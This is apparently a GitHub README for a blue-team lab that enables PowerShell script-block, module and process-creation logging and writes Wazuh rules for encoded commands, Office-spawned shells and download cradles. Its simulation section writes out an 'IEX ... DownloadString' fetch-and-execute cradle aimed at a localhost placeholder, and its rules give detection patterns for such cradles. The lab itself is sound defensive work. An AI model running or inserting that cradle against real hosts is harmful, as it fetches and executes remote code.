# 🛡️ Project Sentinel

## Advanced PowerShell Threat Detection with Wazuh

> **Project Sentinel** is an end-to-end detection engineering project designed to monitor, capture, and alert on suspicious and malicious PowerShell activity using **Wazuh SIEM/XDR**.

The project goes beyond basic process auditing by leveraging deep Windows telemetry, including **PowerShell Script Block Logging**, **Module Logging**, and **Process Creation auditing**. This enables detection of fileless execution, encoded commands, suspicious process relationships, and PowerShell download cradles.

---

## 📌 Project Overview

Modern attackers frequently abuse PowerShell because it is a legitimate Windows component capable of executing code directly in memory.

Project Sentinel addresses this by collecting detailed PowerShell and Windows process telemetry and forwarding it to Wazuh for centralized detection and alerting.

### Key Detection Capabilities

* 🔍 PowerShell command-line monitoring
* 🔐 Base64/encoded PowerShell command detection
* 📜 PowerShell Script Block Logging
* ⚙️ PowerShell Module Logging
* 🧩 Suspicious parent-child process detection
* 🌐 Fileless download cradle detection
* 🚨 Custom Wazuh detection rules
* 🎯 MITRE ATT&CK technique mapping
* 📊 Centralized monitoring through Wazuh Dashboard

---

# 🏗️ Architecture

```text
                    ┌─────────────────────────┐
                    │     Wazuh Dashboard     │
                    │   Security Events /     │
                    │     MITRE ATT&CK        │
                    └────────────┬────────────┘
                                 │
                                 │ Alerts
                                 ▼
                    ┌─────────────────────────┐
                    │      Wazuh Manager      │
                    │                         │
                    │  Custom Detection Rules │
                    │    local_rules.xml      │
                    └────────────┬────────────┘
                                 │
                                 │ Wazuh Agent
                                 ▼
              ┌────────────────────────────────────┐
              │       Windows 10/11 VM             │
              │                                    │
              │  ┌──────────────────────────────┐  │
              │  │ Windows Security Log         │  │
              │  │ Event ID 4688                │  │
              │  │ Process Creation             │  │
              │  └──────────────────────────────┘  │
              │                                    │
              │  ┌──────────────────────────────┐  │
              │  │ PowerShell Operational       │  │
              │  │ Event ID 4104                │  │
              │  │ Script Block Logging         │  │
              │  │                              │  │
              │  │ Event ID 4103                │  │
              │  │ Module Logging               │  │
              │  └──────────────────────────────┘  │
              └────────────────────────────────────┘
```

---

# 🧰 Technology Stack

| Component                 | Technology                               |
| ------------------------- | ---------------------------------------- |
| SIEM / XDR                | Wazuh                                    |
| Endpoint                  | Windows 10 / Windows 11 / Windows Server |
| Agent                     | Wazuh Agent                              |
| Process Telemetry         | Windows Security Event ID 4688           |
| PowerShell Telemetry      | Event ID 4104                            |
| PowerShell Module Logging | Event ID 4103                            |
| Detection Engine          | Wazuh Custom Rules                       |
| Threat Framework          | MITRE ATT&CK                             |

---

# 🎯 MITRE ATT&CK Mapping

Project Sentinel focuses on the following MITRE ATT&CK techniques:

| Technique     | Name                                        | Detection Focus                                                 |
| ------------- | ------------------------------------------- | --------------------------------------------------------------- |
| **T1027**     | Obfuscated/Compressed Files and Information | Encoded PowerShell commands                                     |
| **T1204.002** | Malicious File                              | Suspicious execution initiated through user-facing applications |
| **T1059.001** | PowerShell                                  | Suspicious PowerShell execution                                 |

> **Note:** MITRE mappings should reflect the behavior actually demonstrated by the simulation and the detection rule.

---

# ⚙️ Phase 1 — Configure Windows Telemetry & Wazuh Agent

## 1. Enable PowerShell Script Block Logging

Open Group Policy:

```text
gpedit.msc
```

Navigate to:

```text
Computer Configuration
└── Administrative Templates
    └── Windows Components
        └── Windows PowerShell
            └── Turn on PowerShell Script Block Logging
```

Enable the policy.

This generates **PowerShell Event ID 4104**, which records PowerShell script blocks executed by the system.

---

## 2. Enable PowerShell Module Logging

Navigate to:

```text
Computer Configuration
└── Administrative Templates
    └── Windows Components
        └── Windows PowerShell
            └── Turn on Module Logging
```

Enable the policy.

Configure the required module names according to your lab requirements.

This produces **Event ID 4103**, which provides additional PowerShell pipeline/module telemetry.

---

## 3. Enable Process Creation Auditing

Open:

```text
gpedit.msc
```

Navigate to:

```text
Computer Configuration
└── Windows Settings
    └── Security Settings
        └── Advanced Audit Policy Configuration
            └── System Audit Policies
                └── Detailed Tracking
                    └── Audit Process Creation
```

Enable **Success** auditing.

Also enable:

```text
Include command line in process creation events
```

This allows Windows to record command-line information in **Event ID 4688**.

---

# 🔗 Configure the Wazuh Agent

Open the Wazuh Agent configuration file:

```text
C:\Program Files (x86)\ossec-agent\ossec.conf
```

Add the following configuration:

```xml
<ossec_config>

  <!-- Windows Security Event Log: Process Creation - Event ID 4688 -->
  <localfile>
    <location>Security</location>
    <log_format>eventchannel</log_format>
    <query>Event/System[EventID=4688]</query>
  </localfile>

  <!-- Windows PowerShell Operational Logs:
       Event ID 4104 = Script Block Logging
       Event ID 4103 = Module Logging -->
  <localfile>
    <location>Microsoft-Windows-PowerShell/Operational</location>
    <log_format>eventchannel</log_format>
    <query>Event/System[EventID=4104 or EventID=4103]</query>
  </localfile>

</ossec_config>
```

Restart the Wazuh Agent:

```powershell
Restart-Service wazuh
```

Verify the service:

```powershell
Get-Service wazuh
```

---

# 🧪 Phase 2 — Attack Simulation

> ⚠️ **Lab Safety:** Run these simulations only on a Windows VM or other system you own/control. The examples below are intended to generate telemetry for detection testing.

The goal of this phase is to generate known PowerShell activity and verify that the Wazuh telemetry pipeline is working.

---

## Test 1 — Encoded PowerShell Command

**MITRE ATT&CK: T1027**

Generate a harmless Base64-encoded PowerShell command:

```powershell
$Command = "Write-Host 'Wazuh SIEM Detection Test'"
$Bytes = [System.Text.Encoding]::Unicode.GetBytes($Command)
$Encoded = [Convert]::ToBase64String($Bytes)

powershell.exe -EncodedCommand $Encoded
```

The command only prints:

```text
Wazuh SIEM Detection Test
```

However, the use of `-EncodedCommand` should generate telemetry that can be used to test the detection rule.

---

## Test 2 — Fileless Download Cradle Simulation

**MITRE ATT&CK: T1059.001**

For a controlled lab, the following command references a non-existent local test endpoint:

```powershell
powershell.exe -NoProfile -Command "IEX (New-Object Net.WebClient).DownloadString('http://127.0.0.1/fake-payload')"
```

This is intended to generate suspicious PowerShell telemetry involving:

```text
IEX
Net.WebClient
DownloadString
```

Because the destination is `127.0.0.1` and `/fake-payload` is not a real payload, this can be used to test the detection pipeline without downloading a real malicious file.

---

# 🛡️ Phase 3 — Custom Wazuh Detection Rules

On the Wazuh Manager, open:

```bash
sudo nano /var/ossec/etc/rules/local_rules.xml
```

Add the following rules:

```xml
<group name="powershell,attack,execution">

  <!-- Rule 1: Detect Base64 Encoded PowerShell Commands -->
  <rule id="100101" level="10">
    <if_sid>60000</if_sid>
    <field name="win.system.eventID">4688</field>
    <match>powershell.exe</match>
    <regex>(-(enc|encodedcommand|e)\s+[A-Za-z0-9+/=]{20,})</regex>
    <description>
      Suspicious PowerShell Encoded Command Detected (MITRE: T1027)
    </description>
    <mitre>
      <id>T1027</id>
    </mitre>
  </rule>


  <!-- Rule 2: Suspicious Parent-Child Process -->
  <rule id="100102" level="12">
    <if_sid>60000</if_sid>
    <field name="win.system.eventID">4688</field>
    <match>winword.exe|excel.exe|powerpnt.exe</match>
    <field name="win.eventdata.newProcessName">
      powershell.exe|cmd.exe
    </field>
    <description>
      High-Risk Parent Process Spawned PowerShell/CMD (MITRE: T1204.002)
    </description>
    <mitre>
      <id>T1204.002</id>
    </mitre>
  </rule>


  <!-- Rule 3: Detect PowerShell Download Cradles -->
  <rule id="100103" level="12">
    <if_sid>60000</if_sid>
    <field name="win.system.eventID">4104</field>
    <regex>Net\.WebClient|DownloadString|Invoke-WebRequest</regex>
    <regex>IEX|Invoke-Expression</regex>
    <description>
      PowerShell Fileless Download Cradle / IEX Execution Detected
      (MITRE: T1059.001)
    </description>
    <mitre>
      <id>T1059.001</id>
    </mitre>
  </rule>

</group>
```

---

# 🔄 Restart Wazuh Manager

After saving the rules, validate the configuration before restarting:

```bash
sudo /var/ossec/bin/wazuh-analysisd -t
```

If the configuration is valid, restart the manager:

```bash
sudo systemctl restart wazuh-manager
```

Check the service:

```bash
sudo systemctl status wazuh-manager
```

---

# 📊 Phase 4 — Validation & Monitoring

Log in to the **Wazuh Dashboard**.

Navigate to:

```text
Modules → Security Events
```

Execute the test commands on the Windows endpoint.

Then search for the corresponding rule IDs:

```text
100101
100102
100103
```

---

## Expected Detection Results

| Rule ID    | Detection                                        | Level | MITRE     |
| ---------- | ------------------------------------------------ | ----: | --------- |
| **100101** | Encoded PowerShell command                       |    10 | T1027     |
| **100102** | Suspicious Office → PowerShell/CMD process chain |    12 | T1204.002 |
| **100103** | PowerShell download cradle / IEX                 |    12 | T1059.001 |

---

# 🔎 Validation Checklist

Use this checklist to confirm the project is working:

### Windows Endpoint

* [ ] Wazuh Agent installed
* [ ] Script Block Logging enabled
* [ ] Module Logging enabled
* [ ] Process Creation auditing enabled
* [ ] Command-line auditing enabled
* [ ] Wazuh Agent configuration updated
* [ ] Wazuh Agent restarted
* [ ] Windows events generated successfully

### Wazuh Manager

* [ ] `local_rules.xml` updated
* [ ] Rule syntax validated
* [ ] Wazuh Manager restarted
* [ ] Custom rules loaded
* [ ] Events received from Windows endpoint

### Dashboard

* [ ] Event ID 4688 visible
* [ ] Event ID 4103 visible
* [ ] Event ID 4104 visible
* [ ] Rule `100101` triggered
* [ ] Rule `100102` triggered
* [ ] Rule `100103` triggered
* [ ] MITRE ATT&CK mapping displayed

---

# 🧭 Detection Flow

```text
PowerShell Activity
        │
        ▼
Windows Telemetry
        │
        ├── Event 4688
        │   └── Process Creation + Command Line
        │
        ├── Event 4103
        │   └── PowerShell Module Logging
        │
        └── Event 4104
            └── PowerShell Script Block Logging
        │
        ▼
Wazuh Agent
        │
        ▼
Wazuh Manager
        │
        ▼
Custom Detection Rules
        │
        ├── Rule 100101
        ├── Rule 100102
        └── Rule 100103
        │
        ▼
Wazuh Dashboard
        │
        ▼
Security Alert + MITRE ATT&CK
```

---

# 📁 Suggested Project Structure

```text
Project-Sentinel/
│
├── README.md
│
├── windows/
│   ├── telemetry-configuration.md
│   └── test-commands.ps1
│
├── wazuh/
│   ├── local_rules.xml
│   └── agent-ossec.conf
│
├── documentation/
│   ├── architecture.md
│   ├── detection-logic.md
│   └── validation.md
│
└── screenshots/
    ├── windows-event-4688.png
    ├── powershell-event-4104.png
    ├── wazuh-rule-100101.png
    └── wazuh-rule-100103.png
```

---

# 🎯 Project Objectives

Project Sentinel demonstrates how security teams can build a practical **detection engineering pipeline** for PowerShell threats.

The project focuses on:

1. **Collecting deep endpoint telemetry**
2. **Detecting suspicious PowerShell behavior**
3. **Creating custom SIEM detection rules**
4. **Mapping detections to MITRE ATT&CK**
5. **Validating detections using controlled simulations**
6. **Centralizing alerts in Wazuh**

---

# 🚀 Future Improvements

Possible extensions include:

* Add PowerShell downgrade attack detection
* Detect `-NoProfile`, `-ExecutionPolicy Bypass`, and similar suspicious combinations
* Detect AMSI-related tampering indicators
* Add Windows Defender event telemetry
* Add Sysmon telemetry
* Detect suspicious PowerShell parent processes
* Build multi-event correlation rules
* Add alert severity scoring
* Integrate automated response
* Create MITRE ATT&CK coverage dashboards
* Add Sigma-based detection rules
* Integrate threat intelligence feeds

---

# 📚 Learning Outcomes

After completing Project Sentinel, you should understand:

* How Windows generates security telemetry
* How PowerShell Script Block Logging works
* How Event ID 4688 can expose process execution
* How Wazuh agents collect Windows event channels
* How custom Wazuh rules detect suspicious behavior
* How to map detections to MITRE ATT&CK
* How detection engineering differs from simple log monitoring
* How to validate SIEM detections in a controlled environment

---

# 🏁 Conclusion

**Project Sentinel** demonstrates an end-to-end approach to PowerShell threat detection using Windows telemetry and Wazuh.

Instead of relying only on basic process auditing, the project combines:

```text
Windows Telemetry
        +
PowerShell Visibility
        +
Wazuh SIEM
        +
Custom Detection Rules
        +
MITRE ATT&CK
        =
Advanced PowerShell Detection
```

The result is a practical security monitoring lab that can be expanded into a larger **SOC / Blue Team / Detection Engineering** environment.

> **Project Sentinel — Detect. Investigate. Defend.**
